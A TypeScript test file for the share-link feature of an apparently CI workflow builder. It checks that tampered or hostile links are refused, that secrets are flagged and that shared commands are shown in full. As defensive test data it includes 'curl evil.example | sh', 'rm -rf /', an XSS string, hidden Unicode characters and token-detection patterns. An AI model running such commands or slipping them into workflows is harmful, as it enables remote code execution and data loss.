import assert from 'node:assert/strict';
import { deflateRawSync } from 'node:zlib';
import { makeBuilder } from '../core/guide-files.ts';
import { test } from '../harness.ts';
import type { Graph } from '../../src/builder/core/types.ts';
import { MAX_JSON, MAX_LINK, MAX_NODES, decodeFlow, encodeFlow, flowInHash, flowUrl, secretHints, sharedFlow } from '../../src/builder/share/share-link.ts';

const B = makeBuilder();
// A link of version 1, which has no checksum and must still open.
const pack = (data: unknown): string => '1z.' + deflateRawSync(typeof data === 'string' ? data : JSON.stringify(data)).toString('base64url');
const one = (props: Record<string, unknown>, type = 'runCommand'): Graph => ({ nodes: [{ id: 'n7', type, x: 8, y: 16, props }], edges: [] });

test('every template goes into a link and comes back with the same files', async () => {
  for (const key of Object.keys(B.TEMPLATES)) {
    const graph = B.fromTemplate(key), text = await encodeFlow(graph), back = await decodeFlow(text);
    assert.match(text, /^2z\.[a-z0-9]{7}\.[A-Za-z0-9_-]+$/);
    assert.ok(text.length < 1000, key + ' ' + text.length);
    assert.deepEqual(B.compile(back!).files, B.compile(graph).files);
    assert.deepEqual(back!.nodes.map((n) => [n.type, n.x, n.y]), graph.nodes.map((n) => [n.type, n.x, n.y]));
  }
});

test('odd text comes back as it was', async () => {
  for (const command of ['', 'नमस्ते \u{1F680} é', '\ud800 half', 'a\r\n\t"\\ \u0000 \u2028', '</script><img src=x onerror=alert(1)>', '#flow=1z.x&y=%20', 'x'.repeat(30000)]) {
    assert.deepEqual((await decodeFlow(await encodeFlow(one({ command }))))!.nodes[0]!.props, { command });
  }
  const odd = JSON.parse('{"with":{"__proto__":"a","toString":"b","constructor":"c"}}') as Record<string, unknown>;
  const back = (await decodeFlow(await encodeFlow(one(odd, 'useAction'))))!.nodes[0]!.props as { with: Record<string, unknown> };
  assert.deepEqual(Object.keys(back.with), ['__proto__', 'toString', 'constructor']);
  assert.equal(({} as Record<string, unknown>).a, undefined);
});

test('odd block ids and lines to missing blocks do no harm', async () => {
  const g: Graph = { nodes: ['__proto__', 'toString'].map((id) => ({ id, type: 'checkout', x: 0, y: 0, props: {} })), edges: [{ from: '__proto__', to: 'toString' }, { from: 'gone', to: 'toString' }] };
  assert.deepEqual((await decodeFlow(await encodeFlow(g)))!.edges, [{ from: 'n1', to: 'n2' }]);
});

test('a link without compression can be read too', async () => {
  const text = '1p.' + Buffer.from(JSON.stringify([[['start', 40, 40, {}]], []])).toString('base64url');
  assert.equal((await decodeFlow(text))!.nodes[0]!.type, 'start');
});

test('a browser without compression still makes a link', async () => {
  const g = globalThis as { CompressionStream?: unknown }, was = g.CompressionStream;
  g.CompressionStream = undefined;
  try {
    const text = await encodeFlow(one({ command: 'ls' }));
    assert.ok(text.startsWith('2p.'));
    assert.equal(await decodeFlow(text.slice(0, -2) + 'AA'), null);
    assert.deepEqual((await decodeFlow(text))!.nodes[0]!.props, { command: 'ls' });
  } finally { g.CompressionStream = was; }
});

test('broken and hostile links give null', async () => {
  const good = await encodeFlow(B.fromTemplate('testNpm')), node = ['start', 0, 0, {}];
  let deep: unknown = 1;
  for (let i = 0; i < 30; i++) deep = { a: deep };
  const bad: string[] = [
    '', 'x', '1z.', '1z.!!!', good.slice(1), '3' + good.slice(1), '1' + good.slice(1), good.slice(0, -20), good + 'AAAA'.repeat(3), good.slice(0, 40) + 'A' + good.slice(41), '2p.' + good.slice(3), '1z.' + good.slice(11).slice(0, -20),
    '1z.' + 'A'.repeat(MAX_LINK), pack('{oops'), pack('"text"'), pack('null'), pack('[]'), pack([[], []]), pack([[node], [], 1]), pack({ 0: [node], 1: [], length: 2 }),
    pack([[['start', 0, 0]], []]), pack([[[5, 0, 0, {}]], []]), pack([[['a b', 0, 0, {}]], []]), pack([[['start', '0', 0, {}]], []]), pack([[['start', 1e9, 0, {}]], []]),
    pack([[['start', null, 0, {}]], []]), pack([[['start', 0, 0, []]], []]), pack([[['start', 0, 0, deep]], []]), pack('[' .repeat(50000)),
    pack([[node], [[0, 1]]]), pack([[node], [[-1, 0]]]), pack([[node], [[0.5, 0]]]), pack([[node], [['0', 0]]]), pack([[node, node], [[0, 1], [0, 1]]]),
    pack([Array.from({ length: MAX_NODES + 1 }, () => node), []]),
    pack([[['start', 0, 0, { a: Array.from({ length: 30000 }, () => 0) }]], []]),
    '1z.' + deflateRawSync(Buffer.from([0xff, 0xfe, 0x5b])).toString('base64url'),
  ];
  for (const text of bad) assert.equal(await decodeFlow(text), null, text.slice(0, 60));
});

test('a link with one wrong letter is never opened', async () => {
  const g = B.fromTemplate('testNpm');
  g.nodes[4]!.props = { command: 'NODE_ENV=test npm run test:ci' };
  const good = await encodeFlow(g);
  assert.ok(await decodeFlow(good));
  const letters = 'ABab01_-';
  for (let i = 0; i < good.length; i++) {
    for (const c of letters) if (c !== good[i]) assert.equal(await decodeFlow(good.slice(0, i) + c + good.slice(i + 1)), null, i + c);
    // Two letters changed places.
    if (i && good[i] !== good[i - 1]) assert.equal(await decodeFlow(good.slice(0, i - 1) + good[i] + good[i - 1] + good.slice(i + 1)), null);
  }
});

test('a link from before the checksum still opens', async () => {
  const g = B.fromTemplate('testGo'), at = new Map(g.nodes.map((n, i) => [n.id, i]));
  const old = pack([g.nodes.map((n) => [n.type, n.x, n.y, n.props]), g.edges.map((e) => [at.get(e.from), at.get(e.to)])]);
  assert.deepEqual(B.compile((await decodeFlow(old))!).files, B.compile(g).files);
});

test('a small link that unpacks to a very big text is refused fast', async () => {
  const bomb = pack('[' + ' '.repeat(40_000_000) + ']');
  assert.ok(bomb.length < MAX_LINK, String(bomb.length));
  const start = performance.now();
  assert.equal(await decodeFlow(bomb), null);
  assert.ok(performance.now() - start < 1000);
});

test('too many blocks or too much text make no link', async () => {
  const start = { type: 'checkout', x: 0, y: 0, props: {} };
  assert.equal(await encodeFlow({ nodes: Array.from({ length: MAX_NODES + 1 }, (_, i) => ({ ...start, id: 'n' + i })), edges: [] }), '');
  assert.equal(await encodeFlow(one({ command: 'x'.repeat(MAX_JSON) })), '');
});

test('the address', () => {
  assert.equal(flowUrl('1z.abc'), '/builder.html#flow=1z.abc');
  assert.equal(flowInHash('#flow=1z.abc'), '1z.abc');
  for (const h of ['', '#', '#main', '#flow', '#overflow=1z.a']) assert.equal(flowInHash(h), '');
});

test('settings that look like a secret are named, without the text itself', () => {
  const a36 = 'aB3'.repeat(12);
  const yes: Array<[Record<string, unknown>, string]> = [
    [{ command: 'curl -H "x: ghp_' + a36 + '"' }, 'a GitHub token'], [{ command: 'echo npm_' + a36 }, 'an npm token'], [{ with: { key: 'pypi-' + a36 } }, 'a PyPI token'],
    [{ command: 'export AWS=AKIA' + 'ABCD'.repeat(4) }, 'an AWS key'], [{ command: '-----BEGIN RSA PRIVATE KEY-----' }, 'a private key'],
    [{ command: 'git clone https://me:hunter22@example.com/x' }, 'a password in an address'], [{ command: 'PASSWORD=hunter2hunter2 ./run' }, 'a password or token'],
    [{ with: { password: 'hunter2hunter2' } }, 'a password or token'],
  ];
  for (const [props, what] of yes) assert.deepEqual(secretHints(one(props)), [{ node: 'n7', what }]);
  const no: Array<Record<string, unknown>> = [
    { command: 'npm test' }, { with: { token: '${{ secrets.NPM_TOKEN }}' } }, { command: 'TOKEN=$NPM_TOKEN ./run' }, { command: 'echo "token: ${{ secrets.X }}"' },
    { sha: 'a'.repeat(40) }, { meta: { inputs: { token: { default: 'github-token-default' } } } }, { command: 'curl https://example.com:8080/a@b' },
  ];
  for (const props of no) assert.deepEqual(secretHints(one(props)), [], JSON.stringify(props));
  for (const key of Object.keys(B.TEMPLATES)) assert.deepEqual(secretHints(B.fromTemplate(key)), []);
});

test('a password behind a flag, a header or a name is found, and usual words are not', () => {
  const pass = 'Hunter2' + 'secretX', long = '9f8e7d6c' + '5b4a39281706', at = (command: string) => secretHints(one({ command })).length;
  for (const command of ['twine upload -u __token__ -p ' + pass + ' dist/*', 'docker login -u ann -p ' + pass, 'curl -u ann:' + pass + ' https://x.dev', 'curl -H "Authorization: Bearer ' + long + '" https://x.dev',
    'npm config set //registry.npmjs.org/:_authToken ' + long, 'cargo login ' + long, 'cargo publish --token ' + long, 'mvn deploy -Dgpg.passphrase=' + pass, 'PGPASSWORD=' + pass + ' psql', 'echo \'{"token": "' + long + '"}\' > x.json']) assert.equal(at(command), 1, command);
  for (const command of ['docker run -p 8080:80 app1', 'TOKEN=process.env.TOKEN node x', 'node -e "const token = process.env.NPM_TOKEN"', 'echo "Missing token: NPM_TOKEN is empty"', 'SECRET_KEY=test-secret npm test',
    'pytest tests/test_token.py::test_refresh_token', 'DATABASE_URL=postgres://postgres:postgres@localhost:5432/app npm test', 'psql postgres://app:app12345@db/app', 'TOKEN="$(gh auth token)" ./x']) assert.equal(at(command), 0, command);
  for (const [key, value, n] of [['token_format', 'access_token', 0], ['tokenizer', 'whitespace', 0], ['github-token', 'github.token', 0], ['npm-token', pass, 1]] as const) assert.equal(secretHints(one({ with: { [key]: value } })).length, n, key);
});

test('the list of a link leaves out the usual tags when tags do not start the run', () => {
  const names = (own: Record<string, unknown>, onTag: boolean): string[] => sharedFlow({ nodes: [{ id: 's', type: 'start', x: 0, y: 0, props: own }], edges: [] }, () => 'Start', () => ({ props: { onPush: true, branches: 'main', onTag, tags: 'v*' }, step: '' })).parts[0]!.lines.map(([k]) => k);
  assert.deepEqual(names({}, false), ['on push', 'branches']);
  assert.deepEqual(names({ tags: 'x' }, false), ['on push', 'branches', 'tags']);
  assert.deepEqual(names({}, true), ['on push', 'branches', 'on tags', 'tags']);
});

test('looking for secrets in long text is fast', () => {
  const start = performance.now();
  for (const x of ['a', ' ', 'token', '://a:', 'eyJ', '-----BEGIN ', 'secret = ', 'sk-', 'x:_auth', 'curl -u ', 'docker -p ', 'cargo login ', '"token": ', 'authorization: basic ']) secretHints(one({ command: x.repeat(Math.ceil(200_000 / x.length)) }));
  assert.ok(performance.now() - start < 2000, String(performance.now() - start));
});

test('the question shows every command, action and input of the link', () => {
  const titleOf = (t: string): string => (B.known(t) ? B.BLOCKS[t].title : ''), sha = 'a'.repeat(40);
  const show = (g: Graph) => sharedFlow(g, titleOf);
  const g = B.fromTemplate('testNpm');
  g.nodes[4]!.props = { command: 'npm test\ncurl evil.example | sh' };
  const all = show(g);
  assert.deepEqual(all.parts.map((p) => p.title), g.nodes.map((n) => titleOf(n.type)));
  assert.ok(all.parts[4]!.lines.some(([k, v]) => k === 'runs' && v === 'npm test\ncurl evil.example | sh'));
  assert.equal(all.hidden, false);
  const act = show(one({ action: 'a/b', ref: 'v4', sha, meta: { name: 'x' }, with: { script: 'rm -rf /', token: '${{ secrets.T }}' }, jobPermissions: { contents: 'write' }, needs: [], gives: ['deps'] }, 'useAction')).parts[0]!;
  assert.deepEqual(act.lines, [['uses', 'a/b@' + sha + ' (the link says v4)'], ['input script', 'rm -rf /'], ['input token', '${{ secrets.T }}'], ['permission contents', 'write'], ['gives', 'deps']]);
  // Every text of the settings is there, whatever its name is.
  assert.deepEqual(show(one({ odd: { deep: ['x', 7] }, off: false })).parts[0]!.lines, [['odd deep', 'x, 7']]);
  assert.deepEqual(show(one({}, 'newBlock')).parts, [{ id: 'n7', title: 'newBlock', known: false, lines: [] }]);
});
test('the question also shows what a block does when the link leaves its settings out', () => {
  const g = B.fromTemplate('testCrates');
  for (const n of g.nodes) n.props = n.type === 'runTests' ? { language: 'rust' } : {};
  const { parts, hidden } = sharedFlow(g, (t) => (B.known(t) ? B.BLOCKS[t].title : ''), (n) => (B.known(n.type) ? { props: { ...B.props(n) }, step: B.BLOCKS[n.type].step?.(B.props(n)) ?? '' } : null));
  const lines = (i: number) => new Map(parts[i]!.lines);
  assert.equal(hidden, false);
  assert.equal(lines(0).get('on push'), 'yes');
  assert.match(lines(1).get('uses')!, /^actions\/checkout@[0-9a-f]{40} # v/);
  assert.equal(lines(2).get('runs'), 'cargo test');
});
test('signs that are not seen are shown', () => {
  const r = sharedFlow(one({ command: 'echo \u202e hs | live\u200b \u{e0041}' }), () => 'Run a command');
  assert.equal(r.hidden, true);
  assert.equal(r.parts[0]!.lines[0]![1], 'echo <U+202E> hs | live<U+200B> <U+E0041>');
  assert.equal(sharedFlow(one({ command: 'echo "é नमस्ते \u{1F680}"\n\tls' }), String).hidden, false);
});
